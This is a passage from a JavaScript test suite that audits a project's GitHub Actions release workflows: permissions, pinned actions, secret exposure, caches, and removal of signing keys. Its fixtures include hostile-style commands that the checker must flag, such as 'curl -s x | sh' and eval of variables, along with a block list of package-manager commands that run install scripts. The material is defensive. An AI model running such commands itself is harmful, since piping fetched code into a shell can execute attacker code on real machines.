		if (OUTSIDE_PROGRAMS.has(full)) return;
		if (state.scripts.has(full)) {
			if (state.scripts.get(full).type === 'module') state.entries.add(full);
			return;
		}
		const text = readScript(full);
		if (text === null) return fault(`runs ${path}, which is no file of the checkout`);
		const type = kind === 'run' ? typeOf(full, text) : kind;
		if (!type) return fault(`runs ${path}, which this check cannot read as a script`);
		state.scripts.set(full, { type, text });
		if (type === 'shell') shell(full, text, cwd, 1, new Map());
		if (type === 'module') {
			state.entries.add(full);
			module(full, text);
		}
	}

	function module(path, text) {
		const edges = new Set();
		state.imports.set(path, edges);
		for (const [, , spec] of text.matchAll(IMPORTS)) {
			const target = ['', '.ts', '.mts', '.js', '.mjs', '.cjs', '/index.js']
				.map(ending => posix.normalize(posix.join(posix.dirname(path), spec + ending)))
				.find(candidate => state.scripts.has(candidate) || readScript(candidate) !== null);
			if (!target) continue;
			edges.add(target);
			if (state.scripts.has(target)) continue;
			const imported = readScript(target);
			state.scripts.set(target, { type: 'module', text: imported });
			module(target, imported);
		}
		text.split('\n').forEach((line, i) => {
			if (/^\s*(\/\/|\/?\*)/.test(line)) return;
			for (const m of line.matchAll(DYNAMIC)) {
				if (m[1] || DYNAMIC_EXCEPTIONS.some(e => e.path === path && line.includes(e.text))) continue;
				state.faults.push(`${path}:${i + 1}: ${line.trim().slice(0, 120)}: an import or require whose path this check cannot read`);
			}
		});
	}
}

function typeOf(path, text) {
	const shebang = /^#!(.*)/.exec(text)?.[1] ?? '';
	if (/\b(?:ba|z|k|da)?sh\b/.test(shebang)) return 'shell';
	if (/\bnode\b/.test(shebang)) return 'module';
	if (/\.(?:sh|bash|zsh)$/.test(path)) return 'shell';
	if (/\.(?:mjs|mts|cjs|cts|js|ts)$/.test(path)) return 'module';
	if (/\.swift$/.test(path)) return 'swift';
	return null;
}

/** A module and every module it imports, directly or through others. */
function closure(entry, imports, seen = new Set([entry])) {
	for (const next of imports.get(entry) ?? []) {
		if (!seen.has(next)) {
			seen.add(next);
			closure(next, imports, seen);
		}
	}
	return seen;
}

/** Each `run:` script of a job's steps: its code, the folder it runs in and the line of the workflow it starts on. And
 * what this check cannot follow in them, naming the line: a `run:` written another way than one line or a literal
 * block (`|`), a shell of the step's own, a working directory it cannot resolve, a local action, the job's `defaults`. */
function runScripts(j, file) {
	const sources = [];
	const faults = [];
	const line = i => j.first + i;
	const body = j.body;
	body.forEach((text, i) => {
		if (/^ {4}defaults:/.test(text)) faults.push(`${file}:${line(i)}: ${text.trim()}: the job's defaults, which this check does not read`);
	});
	const starts = body.flatMap((text, i) => (/^ {6}- /.test(text) ? [i] : []));
	starts.forEach((start, n) => {
		const end = starts[n + 1] ?? body.length;
		const key = name => {
			const i = body.slice(start, end).findIndex(text => new RegExp(`^(?: {6}- | {8})${name}:`).test(text));
			return i < 0 ? null : { i: start + i, value: value(body[start + i].replace(new RegExp(`^(?: {6}- | {8})${name}:`), '')) };
		};
		const uses = key('uses');
		if (uses && /^["']?\.\//.test(uses.value)) faults.push(`${file}:${line(uses.i)}: ${body[uses.i].trim()}: a local action, which this check does not follow`);
		const shell = key('shell');
		if (shell && !/^(bash|sh)$/.test(shell.value)) faults.push(`${file}:${line(shell.i)}: ${body[shell.i].trim()}: a shell of the step's own, which this check does not read`);
		const run = key('run');
		if (!run) return;
		const folder = key('working-directory');
		let cwd = '.';
		if (folder) {
			const path = /^(["']?)([\w./-]+)\1$/.exec(folder.value)?.[2];
			if (!path) return faults.push(`${file}:${line(folder.i)}: ${body[folder.i].trim()}: a working directory this check cannot resolve`);
			cwd = posix.normalize(path);
		}
		if (/^\|[-+0-9]*$/.test(run.value)) {
			const lines = [];
			for (const text of body.slice(run.i + 1, end)) {
				if (text.trim() && /^ */.exec(text)[0].length <= 8) break;
				lines.push(text);
			}
			const indent = Math.min(...lines.filter(text => text.trim()).map(text => /^ */.exec(text)[0].length));
			sources.push({ file, code: lines.map(text => text.slice(indent)).join('\n'), cwd, line: line(run.i + 1) });
			return;
		}
		const next = body.slice(run.i + 1, end).find(text => text.trim() && !/^\s*#/.test(text));
		if (/^[>"']/.test(run.value) || (next && /^ */.exec(next)[0].length > 8)) {
			return faults.push(`${file}:${line(run.i)}: ${body[run.i].trim()}: a run: written another way than one plain line or a block (|), which this check does not read`);
		}
		sources.push({ file, code: run.value, cwd, line: line(run.i) });
	});
	return { sources, faults };
}

/** What the release checks read: the workflow's text, its jobs, those that hold the keys, and the scripts of the
 * checkout, with `files` standing in for some or adding others ({ path: text }). Throws for a workflow the reader
 * cannot follow. */
function releaseContext(text, files = {}) {
	const release = jobs(text);
	const holdsKeys = [...release].filter(([, j]) => j.secrets || j.environment).map(([name]) => name);
	const readScript = path => (Object.hasOwn(files, path) ? files[path] : readOr(path));
	return { text, release, holdsKeys, readScript };
}

/** Every script the jobs that hold the keys run, followed as `follow` does, with what the steps' reader found too. */
function followKeyHolders({ release, holdsKeys, readScript }) {
	const read = holdsKeys.map(name => runScripts(release.get(name), '.github/workflows/release.yml'));
	const followed = follow(read.flatMap(r => r.sources), readScript);
	followed.faults.unshift(...read.flatMap(r => r.faults));
	return followed;
}

// ---------------------------------------------------------------------------------------------------------------------
// The checks of the reader itself.

test('a job\'s permissions are read in every form, and a form not understood counts as write', () => {
	const read = lines => readPermissions(['    permissions:' + lines[0], ...lines.slice(1), '    steps: []']);
	assert.deepEqual(read([' write-all']), { '*': 'write' });
	assert.deepEqual(read([' read-all']), { '*': 'read' });
	assert.deepEqual(read([' "write-all" # all']), { '*': 'write' });
	assert.deepEqual(read([' { contents: write }']), { contents: 'write' });
	assert.deepEqual(read([' {contents: read, "actions": \'write\'}']), { contents: 'read', actions: 'write' });
	assert.deepEqual(read([' {}']), {});
	assert.deepEqual(read([' {} # none']), {});
	assert.deepEqual(read(['', '      contents: "write"']), { contents: 'write' });
	assert.deepEqual(read(['', '      "actions": write']), { actions: 'write' });
	assert.deepEqual(read(['', "      'id-token': 'write' # why"]), { 'id-token': 'write' });
	assert.deepEqual(read(['', '        contents: write', '        actions: read']), { contents: 'write', actions: 'read' });
	assert.deepEqual(read([' ${{ fromJSON(x) }}']), { 'unreadable: ${{ fromJSON(x) }}': 'write' });
	assert.deepEqual(read(['', '      contents: *perm']), { 'unreadable: contents: *perm': 'write' });
	assert.deepEqual(read([' { contents: read, nested: { a: b } }']), { contents: 'read', 'unreadable: nested: { a: b }': 'write' });
	assert.equal(readPermissions(['    steps: []']), null);
	assert.deepEqual(readPermissions(['    "permissions":', '      contents: write']), { contents: 'write' });
	// The forms GitHub refuses, each read as write rather than as nothing (#1118).
	const write = permissions => assert.ok(permissions && Object.values(permissions).includes('write'), JSON.stringify(permissions));
	write(readPermissions(['    ? permissions', '    : write-all', '    steps: []']));
	write(readPermissions(['    permissions:', '      contents: read', '    permissions: write-all']));
	write(readPermissions(['    permissions: {}', '    permissions:', '      contents: read']));
	write(readPermissions(['    permissions:', '\tcontents: write', '    steps: []']));
	write(readPermissions(['    permissions:', '      contents: read', '    \tactions: write']));
	write(readPermissions(['\tpermissions: write-all', '    steps: []']));
	// A tab inside a script is the script's.
	assert.deepEqual(readPermissions(['    permissions:', '      contents: read', '    steps:', '      - run: |', '          cat <<-EOF', '          \t\tx', '          \tEOF']), { contents: 'read' });
});

test('no workflow uses a YAML anchor or alias: none is used, and an alias would carry a secret or a permission into another job unseen', () => {
	for (const [anchored, expected] of [
		['        env: &notary', true], ['      - env: *notary', true], ['    permissions: *perms', true], ['      - *step', true],
		['      <<: *defaults', true], ['    needs: [*a]', true], ['    x: {a: *b}', true],
		['        run: a && b', false], ['        run: ls pi2-*.dmg', false], ["      - cron: '0 * * * *'", false],
		['    tags: ["v*"]', false], ['        run: echo "*x &y"', false], ['  # &a *b', false], ['        run: |\n          *) echo &x\n          *y', false],
	]) assert.equal(anchors(anchored).length > 0, expected, anchored);
	for (const name of workflows) assert.deepEqual(anchors(read(name)), [], `${name} uses YAML anchors or aliases, which this test refuses`);
});

test('a job\'s permissions are read whole, comments between them included', () => {
	const found = jobs(['jobs:', '  sign:', '    permissions:', '      # why', '      contents: read', '', '      # and why', '      actions: write', '    steps:', '      - run: true', ''].join('\n'));
	assert.deepEqual(found.get('sign').permissions, { contents: 'read', actions: 'write' });
	assert.deepEqual(jobs('jobs:\n  a:\n    permissions: {}\n    steps: []\n').get('a').permissions, {});
	assert.equal(jobs('jobs:\n  a:\n    steps: []\n').get('a').permissions, null);
});

test('a job runs to the next job\'s key, whatever the indentation of the comments and blank lines between (#1118)', () => {
	const found = jobs([
		'jobs:', '  a:', '# a note at column 0', '    runs-on: x', ' # one space in', '', '   ', '    environment: release',
		'#', '    steps:', '# between steps', '      - run: true', '#', '        env:', '          X: ${{ secrets.A }}',
		'  # before b', '  b:', '#', '    needs: a', '    permissions:', '# inside the block', '      contents: write', '',
	].join('\n'));
	assert.deepEqual([...found.keys()], ['a', 'b']);
	assert.equal(found.get('a').environment, 'release');
	assert.equal(found.get('a').secrets, true);
	assert.equal(steps(found.get('a')).length, 1);
	assert.deepEqual(found.get('b').needs, ['a']);
	assert.deepEqual(found.get('b').permissions, { contents: 'write' });
	// A top-level key after the jobs ends the last one.
	const ended = jobs('jobs:\n  a:\n    steps: []\n# note\npermissions: {}\n');
	assert.doesNotMatch(ended.get('a').code, /permissions/);
});

test('a workflow whose shape the reader cannot follow is refused, naming the line', () => {
	const base = ['on: push', 'jobs:', '  a:', '    runs-on: x', '    steps:', '      - run: true'];
	for (const [what, lines, line] of [
		['a tab', [...base, '\t    environment: release'], 7],
		['a tab after spaces', [...base.slice(0, 4), '  \t  environment: release', ...base.slice(4)], 5],
		['a second document', [...base, '---', 'jobs:'], 7],
		['a directive', ['%YAML 1.2', ...base], 1],
		['jobs given twice', [...base, 'jobs:', '  b:', '    environment: release'], 7],
		['a job given twice', [...base, '  a:', '    environment: release'], 7],
		['a job at three spaces', [...base, '   b:', '    environment: release'], 7],
		['a job on one line', [...base, '  b: { environment: release }'], 7],
		['a quoted job', [...base, '  "b":', '    environment: release'], 7],
		['a job\'s key quoted', [...base, '    "environment": release'], 7],
		['a job\'s key explicit', [...base, '    ? environment', '    : release'], 7],
		['a job\'s key given twice', [...base, '    runs-on: y'], 7],
		['a key no job has', [...base, '    environmnt: release'], 7],
		['a job\'s keys deeper', [...base, '  b:', '      environment: release'], 8],
		['a line between the levels', [...base, '   environment: release'], 7],
		['a step not six spaces in', [...base.slice(0, 5), '        - run: true'], 6],
		['a list item as a job\'s key', [...base, '    - environment: release'], 7],
		['an alias', [...base, '    env: *x'], 7],
		['jobs on one line', ['on: push', 'jobs: {}'], 2],
	]) {
		assert.throws(() => jobs(lines.join('\n')), new RegExp(`line ${line}:`), what);
	}
	assert.throws(() => jobs('on: push\n'), /no jobs/);
	assert.doesNotThrow(() => jobs([...base.slice(0, 5), '      - run: |', '          cat <<-EOF', '          \t\tx', '          \tEOF'].join('\n')));
	for (const name of workflows) assert.doesNotThrow(() => jobs(read(name)), name);
});

test('every way a script is run is followed (#1118)', () => {
	const files = {
		'app/extra.sh': 'true\n', 'app/extra.mjs': 'import "./more.mjs";\n', 'app/more.mjs': '', 'engine/scripts/x.ts': 'import { y } from "./y.ts";\n',
		'engine/scripts/y.ts': '', 'app/run-me': '#!/bin/bash\n./extra.sh\n', 'app/sub/inner.sh': 'true\n', 'app/extra.py': '',
	};
	const found = code => {
		const followed = follow([{ file: 'x', code, cwd: 'app', line: 1 }], path => files[path] ?? null);
		assert.deepEqual(followed.faults, [], code);
		return [...followed.scripts.keys()].sort();
	};
	for (const code of [
		'./extra.sh', 'bash extra.sh', 'bash -e extra.sh', 'bash -eo pipefail extra.sh', 'bash --noprofile --norc -e extra.sh', 'bash -- extra.sh',
		'zsh extra.sh', 'sh -c ./extra.sh', "sh -c './extra.sh'", 'zsh -c "bash extra.sh"', 'bash -ec \'cd . && ./extra.sh\'',
		'. extra.sh', '. ./extra.sh', 'source extra.sh', 'exec ./extra.sh', 'exec bash extra.sh', 'env A=1 B=2 ./extra.sh',
		'env -i bash extra.sh', '/usr/bin/env bash extra.sh', 'env -S "bash extra.sh"', 'nice ./extra.sh', 'nice -n 5 bash extra.sh', 'nohup ./extra.sh &',
		'echo x | xargs bash extra.sh', 'xargs -n 1 ./extra.sh < list', 'xargs -I {} sh -c "./extra.sh {}"', 'command ./extra.sh', 'time ./extra.sh',
		'timeout 10 ./extra.sh', 'sudo -u x ./extra.sh', 'X=./extra.sh; $X', 'X=extra.sh; bash "$X"', 'D=.; "${D}/extra.sh"',
		'if true; then ./extra.sh; fi', 'true && ./extra.sh || false', '(cd . && ./extra.sh)', 'x=$(./extra.sh)', 'x="$(echo "$(./extra.sh)")"',
		'x=`./extra.sh`', "trap './extra.sh' EXIT", 'cat <<EOF\n$(./extra.sh)\nEOF', './extra.sh 2>&1 | tee log', 'LC_ALL=C ./extra.sh',
		'case $x in\n  a) ./extra.sh ;;\n  *) true ;;\nesac', 'f() { ./extra.sh; }', 'for f in a b; do ./extra.sh "$f"; done',
		'while read -r x; do ./extra.sh; done < list', 'diff <(./extra.sh) x', '{ ./extra.sh; } >&2', 'ls \\\n  && ./extra.sh',
	]) assert.deepEqual(found(code), ['app/extra.sh'], code);
	assert.deepEqual(found('./sub/inner.sh'), ['app/sub/inner.sh']);
	assert.deepEqual(found('./run-me'), ['app/extra.sh', 'app/run-me']);
	assert.deepEqual(found('python3 extra.py'), ['app/extra.py']);
	for (const code of [
		'node extra.mjs', 'node --input-type=module extra.mjs', 'node --no-warnings extra.mjs a b', 'NODE="$(command -v node)"; "$NODE" extra.mjs',
		'nice node extra.mjs', 'node --import ./extra.mjs -e 1', 'node --test extra.mjs',
	]) assert.deepEqual(found(code), ['app/extra.mjs', 'app/more.mjs'], code);
	assert.deepEqual(found('NODE="$(command -v node)"\n"$NODE" ../engine/scripts/x.ts "$ENGINE" >/dev/null'), ['engine/scripts/x.ts', 'engine/scripts/y.ts']);
	// What runs no script of the repository.
	for (const code of [
		'echo ./extra.sh', 'echo "bash extra.sh"', '# ./extra.sh', "cat > f <<'EOF'\n./extra.sh\nEOF", 'cat > f <<EOF\n./extra.sh\nEOF',
		'[[ -x ./extra.sh ]] && true', 'cp ./extra.sh x', 'command -v node', '/usr/bin/true', '/usr/libexec/PlistBuddy -c "Print :X" f',
		'swift build -c release', 'npm ci --ignore-scripts', 'A=("$APP"); B=(-x -y)', '(( n > 1 )) && true', 'x=$((1 + 2))',
		'for f in "$@"; do echo "$f"; done', 'case "$MODE" in dev) X=1 ;; *) exit 1 ;; esac', '[ -z "$X" ] || exit 1', 'node -e "1"',
		'exec >log 2>&1', 'text="${text//\\$\\(A\\)/$team.}"', 'echo "${1:+ $*}" ${#X} $# "${X:-$(date)}"', 'B="${0:A:h}/x"',
	]) assert.deepEqual(found(code), [], code);
});

test('a way of running a script this check cannot follow fails, naming the line (#1118)', () => {
	const faults = code => follow([{ file: 'app/x.sh', code: `true\n${code}`, cwd: 'app', line: 1 }], path => (path === 'app/extra.sh' ? 'true' : null)).faults;
	for (const [code, why] of [
		['bash "$EXTRA"', /cannot resolve/], ['. "$HOME/x.sh"', /cannot resolve/], ['source $1', /cannot resolve/], ['eval "$x"', /eval/],
		['eval ./extra.sh', /eval/], ['"$TOOL" x', /cannot resolve/], ['$(echo bash) extra.sh', /cannot resolve/],
		["bash <<'EOF'\necho hi\nEOF", /here-document/], ["bash <<< 'echo hi'", /here-document/], ['curl -s x | sh', /standard input/],
		['sh -c "$CMD"', /cannot resolve/], ['sh -s < x', /standard input/], ['bash -', /standard input/], ['node', /standard input/],
		['node -', /standard input/], ['node "$SCRIPT"', /cannot resolve/], ['node -e "$CODE"', /cannot resolve/], ['echo x | xargs bash', /xargs/],
		['./missing.sh', /no file of the checkout/], ['bash missing.sh', /no file of the checkout/], ['X=a; X=b; $X', /cannot resolve/],
		['bash /tmp/x.sh', /outside the checkout/], ['bash ../../x.sh', /outside the checkout/], ['source <(echo true)', /cannot resolve/],
		['nice "$X"', /cannot resolve/], ['exec "$X"', /cannot resolve/], ['env "$X"', /cannot resolve/], ['${{ inputs.x }}', /cannot resolve/],
		['bash ./*.sh', /cannot resolve/], ['echo "x', /cannot read/], ['x=$(true', /cannot read/], ['cat <<EOF\nx', /cannot read/],
		['trap "$X" EXIT', /cannot resolve/], ['node --test', /cannot list/], ['swift "$X"', /cannot resolve/],
	]) {
		const found = faults(code);
		assert.equal(found.length, 1, `${code}: ${found.join('; ')}`);
		assert.match(found[0], /^app\/x\.sh:2: /, code);
		assert.match(found[0], why, code);
	}
});

test('a module\'s imports are followed, and one whose path cannot be read fails', () => {
	const files = {
		'app/a.mjs': 'import { b } from "./b.mjs";\nexport * from \'./c.mjs\';\nconst d = await import("./d.mjs");\nconst e = require(`./e.cjs`);\nimport "node:fs";\nimport "./missing.mjs";',
		'app/b.mjs': '', 'app/c.mjs': 'import x from "../engine/f.ts";', 'app/d.mjs': '', 'app/e.cjs': '', 'engine/f.ts': '',
		'app/dynamic.mjs': 'await import(process.env.X);\n// import(notThis)\nrequire(name);',
	};
	const followed = follow([{ file: 'x', code: 'node a.mjs', cwd: 'app', line: 1 }], path => files[path] ?? null);
	assert.deepEqual(followed.faults, []);
	assert.deepEqual([...followed.scripts.keys()].sort(), ['app/a.mjs', 'app/b.mjs', 'app/c.mjs', 'app/d.mjs', 'app/e.cjs', 'engine/f.ts']);
	assert.deepEqual([...closure('app/a.mjs', followed.imports)].sort(), ['app/a.mjs', 'app/b.mjs', 'app/c.mjs', 'app/d.mjs', 'app/e.cjs', 'engine/f.ts']);
	const dynamic = follow([{ file: 'x', code: 'node dynamic.mjs', cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
	assert.deepEqual(dynamic.map(f => /^[^:]+:\d+/.exec(f)[0]), ['app/dynamic.mjs:1', 'app/dynamic.mjs:3']);
});

test('a secret is seen in every form a workflow can name it', () => {
	for (const named of [
		'X: ${{ secrets.SPARKLE_PRIVATE_KEY }}',
		"X: ${{ secrets['SPARKLE_PRIVATE_KEY'] }}",
		'X: ${{secrets [ "SPARKLE_PRIVATE_KEY" ]}}',
		'X: ${{ toJSON(secrets) }}',
		'X: ${{ format(\'{0}\', secrets.A) }}',
		'X: ${{\n  secrets.A\n}}',
		'run: echo hi # ${{ secrets.A }}',
		'    secrets: inherit',
		'secrets: inherit # all of them',
	]) assert.equal(namesSecrets(named), true, named);
	for (const plain of ['run: echo "no secrets here"', 'X: ${{ vars.SPARKLE_PUBLIC_KEY }}', 'X: ${{ github.token }} secrets', '# secrets.X', 'X: ${{ inputs.secretsfolder }}']) {
		assert.equal(namesSecrets(plain), false, plain);
	}
});

test('where the keys are, only npm ci with --ignore-scripts may run a package tool', () => {
	for (const refused of [
		'npm ci', 'npm install', 'npm i', 'npm add left-pad', 'npm exec foo', 'npm x foo', 'npm it', 'npm install-test',
		'npm cit', 'npm install-ci-test', 'npm rebuild', 'npm update', 'npm link', 'npm run build', 'npm test', 'npm start',
		'npx foo', 'yarn', 'yarn install --ignore-scripts', 'pnpm i', 'pnpx foo', 'bun install', 'bunx foo', 'node-gyp rebuild',
		'corepack enable', '/usr/local/bin/npm ci', 'npm ci --ignore-scripts=false', 'npm ci --ignore-scripts-not',
		'npm exec --ignore-scripts foo', 'npm ci; npm ci --ignore-scripts', 'true && npm exec foo', '(cd x && npm rebuild)',
		'npm --prefix engine ci --ignore-scripts',
	]) assert.notDeepEqual(withScripts(refused), [], refused);
	for (const allowed of [
		'npm ci --ignore-scripts', 'npm ci --omit=dev --ignore-scripts --no-audit --no-fund >/dev/null 2>&1',
		'(cd "$ENGINE" && npm ci --omit=dev --ignore-scripts --no-audit --no-fund >/dev/null 2>&1)', 'npm ci --ignore-scripts=true',
		'ls node_modules', 'echo npm-shrinkwrap.json', 'cat .npmrc', 'package-manager-cache: false', 'mynpm ci',
	]) assert.deepEqual(withScripts(allowed), [], allowed);
});

// ---------------------------------------------------------------------------------------------------------------------
// Every workflow.

test('every workflow is read', () => {
	assert.ok(workflows.includes('release.yml') && workflows.includes('ci.yml') && workflows.includes('relay.yml'), workflows.join(', '));
});

test('every action is pinned to a full commit, with its version beside it', () => {
	const faults = [];
	const commits = new Map();
	for (const name of workflows) {
		read(name).split('\n').forEach((line, i) => {
			const m = USES.exec(line);
			if (!m) return;
			const [, ref, rest] = m;
			const where = `${name}:${i + 1}: ${ref}`;
			// An action of this repository's own is its own commit's.
			if (ref.startsWith('./')) return;
			const pin = /^([\w.-]+\/[\w.-]+(?:\/[^@\s]+)?)@([0-9a-f]{40})$/.exec(ref);
			if (!pin) return faults.push(`${where} is not pinned to a full commit`);
			if (!/^\s+# v\d+(\.\d+)*\b/.test(rest)) faults.push(`${where} has no version beside it (# vN.N.N)`);
			const [, action, commit] = pin;
			const seen = commits.get(action);
			if (seen && seen.commit !== commit) faults.push(`${where} is not the commit ${seen.where} pins`);
			else if (!seen) commits.set(action, { commit, where });
		});
	}
	assert.deepEqual(faults, []);
	assert.ok(commits.size > 0, 'no action found at all: the pattern no longer reads the workflows');
});

test('relay.yml: no deploying job runs unless the check of its environment passed first', () => {
	const relay = jobs(read('relay.yml'));
	const checks = [...relay].filter(([, j]) => /node scripts\/check-environment\.mjs "\$ENVIRONMENT"/.test(j.code)).map(([name]) => name);
	assert.equal(checks.length, 1, 'one job checks the environment');
	const check = relay.get(checks[0]);
	assert.equal(check.environment, null, 'the check names no environment, which would create it');
	assert.equal(check.secrets, false);
	assert.deepEqual(check.permissions, { actions: 'read', contents: 'read' });
	assert.match(check.code, /ENVIRONMENT:\s*relay-\$\{\{\s*inputs\.relay\s*\}\}/);
	const deploying = [...relay].filter(([, j]) => j.environment);
	assert.deepEqual(deploying.map(([, j]) => j.environment).sort(), ['relay-development', 'relay-production']);
	for (const [name, j] of deploying) {
		assert.ok(j.needs.includes(checks[0]), `${name} does not wait for ${checks[0]}`);
		// The job's own condition must not run it whatever the jobs it needs did (always(), failure(), !cancelled()).
		assert.doesNotMatch(/^ {4}if:\s*(.+)$/m.exec(j.code)?.[1] ?? '', /always\(\)|failure\(\)|cancelled\(\)/, name);
	}
	assert.match(read('relay.yml'), /^permissions:\s*\{\}\s*(#.*)?$/m);
});

// ---------------------------------------------------------------------------------------------------------------------
// release.yml. Each check is a function of a workflow's text and the scripts it runs, so that the faults planted below
// can be run through all of them.

const drafting = release => [...release].filter(([, j]) => /gh release create/.test(j.code)).map(([name]) => name);

const RELEASE_CHECKS = {
	'the reader of the jobs finds them': ({ release, holdsKeys }) => {
		assert.deepEqual(holdsKeys.map(name => release.get(name).environment), holdsKeys.map(() => 'release'));
		assert.ok(holdsKeys.length > 0, 'no job holds the release secrets: the reader no longer finds them');
	},

	'the run gives its token nothing, and each job says what its own may do': ({ text, release }) => {
		assert.match(text, /^permissions:\s*\{\}\s*(#.*)?$/m);
		// Nor a secret to every job, through the workflow's own `env:` or anything else above the jobs.
		assert.equal(namesSecrets(text.split(/^jobs:\s*$/m)[0]), false, 'the workflow names a secret outside its jobs');
		for (const [name, j] of release) assert.ok(j.permissions, `${name} names no permissions of its own`);
	},

	'only the job that drafts can write, and it holds no key and runs nothing of the repository': ({ release, holdsKeys }) => {
		const writers = [...release].filter(([, j]) => Object.values(j.permissions ?? {}).includes('write')).map(([name]) => name);
		const drafts = drafting(release);
		assert.deepEqual(writers, drafts, 'the jobs whose token can write are not just the one that drafts');
		assert.equal(drafts.length, 1);
		const draft = release.get(drafts[0]);
		assert.equal(draft.permissions.contents, 'write');
		assert.deepEqual(Object.keys(draft.permissions).sort(), ['actions', 'contents'], 'the drafting job asks for more than it needs');
		assert.equal(draft.environment, null, 'the drafting job has an environment');
		assert.equal(draft.secrets, false, 'the drafting job is given a secret');
		// Nothing of the repository is checked out, so nothing a commit holds runs with that token.
		assert.doesNotMatch(draft.code, /actions\/checkout@|\.\/|\bnode\b|\bnpm\b|\bbash\b|\.sh\b/);
		for (const name of holdsKeys) {
			assert.deepEqual(Object.values(release.get(name).permissions ?? {}).filter(access => access !== 'read'), [], name);
		}
		// It drafts what the build made and checked: it waits for that job, and is handed exactly the files it uploads.
		const build = [...release].filter(([, j]) => /check-release-build\.mts/.test(j.code)).map(([name]) => name);
		assert.equal(build.length, 1);
		assert.ok(before(release, drafts[0]).has(build[0]), `${drafts[0]} does not wait for ${build[0]}`);
		const handed = /uses:\s*actions\/upload-artifact@[\s\S]*?path:\s*\|\n((?:\s+app\/build\/release\/\S+\n)+)/.exec(release.get(build[0]).code)?.[1];
		assert.ok(handed, `${build[0]} hands nothing on`);
		assert.deepEqual(handed.trim().split(/\s+/).map(path => path.replace('app/build/release/', '')).sort(), ['appcast.xml', 'notes.md', 'pi2-*.dmg', 'pi2-*.zip']);
	},

	'the draft is made from the very upload the signing job reported, not from whatever has its name': ({ release }) => {
		const [build] = [...release].filter(([, j]) => steps(j).some(step => /uses:\s*actions\/upload-artifact@/.test(step))).map(([name]) => name);
		assert.ok(build, 'no job uploads the build');
		const upload = steps(release.get(build)).find(step => /uses:\s*actions\/upload-artifact@/.test(step));
		const id = /^\s+-?\s*id:\s*([\w-]+)/m.exec(upload)?.[1];
		assert.ok(id, 'the upload step has no id, so its artifact-id cannot be handed on');
		const outputs = /^ {4}outputs:\n((?: {6}.+\n?)+)/m.exec(release.get(build).text)?.[1] ?? '';
		const output = new RegExp(`^ {6}([\\w-]+):\\s*\\$\\{\\{\\s*steps\\.${id}\\.outputs\\.artifact-id\\s*\\}\\}`, 'm').exec(outputs)?.[1];
		assert.ok(output, `${build} does not hand on its upload's artifact-id as an output`);
		const [draft] = drafting(release);
		const downloads = steps(release.get(draft)).filter(step => /uses:\s*actions\/download-artifact@/.test(step));
		assert.equal(downloads.length, 1);
		assert.match(downloads[0], new RegExp(`^\\s+artifact-ids:\\s*\\$\\{\\{\\s*needs\\.${build}\\.outputs\\.${output}\\s*\\}\\}\\s*$`, 'm'));
		assert.doesNotMatch(downloads[0], /^\s+(name|pattern|merge-multiple|run-id|repository|github-token|digest-mismatch):/m, 'the download is chosen or checked by something besides the ID');
		assert.ok(release.get(draft).needs.includes(build));
	},

	'no cache reaches a job that holds the keys': ({ release, holdsKeys }) => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			assert.ok(found.length > 0, name);
			for (const step of found) {
				assert.doesNotMatch(step, /uses:\s*actions\/cache(\/\w+)?@/, `${name}: ${step.trim()}`);
				if (!/uses:\s*actions\/setup-(node|python|go|java|dotnet)@/.test(step)) continue;
				assert.doesNotMatch(step, /^\s+cache(-dependency-path)?:/m, `${name}: ${step.trim()}`);
				if (/setup-node@/.test(step)) assert.match(step, /^\s+package-manager-cache:\s*false\s*$/m, `${name}: setup-node may turn its cache on by itself`);
			}
		}
	},

	'the keys are gone before the packaged app and its engine start, and not before the last step that needs them': ({ release, holdsKeys }) => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			const at = pattern => found.findIndex(step => pattern.test(step));
			const removal = at(/security delete-keychain "\$RUNNER_TEMP\/signing\.keychain-db"/);
			assert.ok(removal >= 0, `${name} never removes the signing keychain`);
			assert.match(found[removal], /^\s+if:\s*always\(\)\s*$/m, 'the keys must go whatever failed before');
			// Every file the job decoded into RUNNER_TEMP, by one `rm -f`, which tries each whatever happens to the others:
			// the notary key, pi² Remote's profile (#1105) and the certificate, which stays there if its import failed
			// (#1118). The step runs under bash -e, so a second `rm` would not run once the first had failed.
			const removed = [...found[removal].matchAll(/^\s+rm -f ([^\n]*)$/gm)];
			for (const file of ['notary.p8', 'pi2-remote.provisionprofile', 'developer-id.p12']) {
				const by = removed.filter(([, files]) => files.includes(`"$RUNNER_TEMP/${file}"`));
				assert.equal(by.length, 1, `the removal does not delete ${file} with rm -f`);
				assert.equal(by[0], removed[0], `${file} is not deleted by the removal's first rm -f, with the others`);
			}
			// And the step fails if a key is still there, rather than swallow a delete that did not happen.
			for (const file of ['signing.keychain-db', 'notary.p8', 'developer-id.p12']) {
				assert.ok(found[removal].includes(`[ -e "$RUNNER_TEMP/${file}" ]`), `the removal does not check that ${file} is gone`);
			}
			assert.match(found[removal], /\bexit 1\b/);
			assert.doesNotMatch(found[removal], /^\s+continue-on-error:/m);
			for (const needs of [/\.\/build\.sh release/, /\.\/release\.sh/, /spctl --assess/, /stapler validate/]) {
				const step = at(needs);
				assert.ok(step >= 0 && step < removal, `${needs} runs after the keys are gone`);
			}
			for (const later of [/check-release-build\.mts[^\n]*--open-app/, /uses:\s*actions\/upload-artifact@/]) {
				const step = at(later);
				assert.ok(step > removal, `${later} runs while the keys are there`);
			}
			// Nothing after the removal is handed a key again.
			for (const step of found.slice(removal + 1)) {
				assert.doesNotMatch(step, /secrets|notary\.p8|keychain-db|developer-id\.p12|SIGN_IDENTITY|SPARKLE_PRIVATE_KEY/, step.trim());
			}
		}
	},

	'the draft refuses an empty or malformed artifact ID before it downloads anything': ({ release }) => {
		// download-artifact with an empty artifact-ids downloads every artifact of the run.
		const [draft] = drafting(release);
		const found = steps(release.get(draft));
		const download = found.findIndex(step => /uses:\s*actions\/download-artifact@/.test(step));
		const output = /^\s+artifact-ids:\s*(\$\{\{\s*needs\.[\w-]+\.outputs\.[\w-]+\s*\}\})\s*$/m.exec(found[download] ?? '')?.[1];
		assert.ok(output, 'the download names no artifact ID from a job output');
		const escape = s => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
		const guards = found.slice(0, download).filter(step => {
			const variable = new RegExp(`^\\s+([A-Z_][A-Z0-9_]*):\\s*${escape(output)}\\s*$`, 'm').exec(step)?.[1];
			if (!variable) return false;
			const script = /^\s+run:\s*\|\n([\s\S]*)$/m.exec(step)?.[1] ?? '';
			return !/\$\{\{/.test(script)
